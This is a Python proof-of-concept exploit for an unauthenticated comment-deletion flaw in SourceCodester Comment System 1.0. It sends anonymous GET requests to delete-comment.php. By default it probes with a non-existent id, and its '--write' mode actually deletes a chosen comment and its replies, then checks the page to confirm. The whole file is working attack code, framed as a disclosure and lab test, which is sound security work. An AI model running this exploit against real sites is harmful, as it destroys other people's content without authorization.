#!/usr/bin/env python3
"""
V-3 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated delete of any comment, cascading to its replies (CWE-862 / CWE-306)

Type        : CWE-862 (also CWE-306)
Component   : endpoint/delete-comment.php:4-14
Affected    : 1.0 (nid 16994)
Why it works: a plain GET `delete-comment.php?comment=<id>` runs
              DELETE FROM tbl_comment WHERE tbl_comment_id = :id and then
              DELETE FROM tbl_reply  WHERE tbl_comment_id = :id
              with no session, no CSRF token and no ownership check. One anonymous GET removes a
              comment and every reply under it.

Modes
  default  read-only probe: id 999999 matches 0 rows (no data deleted).
  --write  deletes the given comment (lab only) and reports the effect on replies.
"""
import argparse
import re
import sys
import urllib.parse
import urllib.request


def get(url, timeout=20):
    req = urllib.request.Request(url, method="GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def count_replies(page, comment_id):
    """number of <div class="reply"> blocks rendered under the given comment block"""
    m = re.search(r'id="comment-' + str(comment_id) + r'"', page)
    if not m:
        return None
    tail = page[m.start(): m.start() + 20000]
    nxt = re.search(r'<div class="comment"', tail[100:])
    return tail[:100 + (nxt.start() if nxt else len(tail))].count('class="reply"')


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--comment-id", type=int, default=1)
    ap.add_argument("--write", action="store_true")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    cid = a.comment_id if a.write else 999999
    if a.write:
        st0, page0 = get(base + "/index.php")
        n_before = count_replies(page0, cid)
        print("[*] before: replies under comment %d = %s" % (cid, n_before))

    st, body = get(base + "/endpoint/delete-comment.php?comment=%d" % cid)
    if st in (301, 302):
        print("[+] not vulnerable: redirect (login required?)")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2

    if "Deleted Successfully" in body or "delete" in body.lower():
        print("[*] anonymous DELETE executed (HTTP 200, success alert)")
        if not a.write:
            print("[?] probe id=999999 deleted 0 rows. Re-run with --write on a lab to confirm.")
            return 2
        st1, page1 = get(base + "/index.php")
        gone = ('id="comment-%d"' % cid) not in page1
        n_after = count_replies(page1, cid)
        print("[*] after : comment block gone = %s, replies under it = %s" % (gone, n_after))
        if gone:
            print("[1] VULNERABLE: comment %d deleted anonymously%s"
                  % (cid, " (and its replies)" if n_before else ""))
            return 1
        print("[?] comment still present (different id?)")
        return 2

    print("[?] no success indicator (HTTP 200)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
